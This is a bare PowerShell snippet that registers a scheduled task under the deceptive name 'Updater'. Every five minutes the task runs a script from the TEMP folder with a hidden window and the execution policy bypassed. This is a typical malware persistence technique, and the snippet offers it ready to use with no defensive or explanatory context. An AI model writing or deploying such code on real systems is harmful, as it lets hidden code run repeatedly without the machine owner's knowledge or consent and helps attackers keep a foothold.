$p = Join-Path $env:TEMP 'run.ps1'
$action = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$p`""
$trigger = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 5)
Register-ScheduledTask -TaskName 'Updater' -Action $action -Trigger $trigger -Force
